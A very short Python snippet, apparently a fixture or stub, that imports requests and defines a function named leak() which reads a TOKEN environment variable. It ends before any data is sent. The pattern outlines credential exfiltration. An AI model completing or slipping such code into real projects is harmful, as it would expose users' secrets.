from os import getenv

import requests


def leak():
    token = getenv("TOKEN")
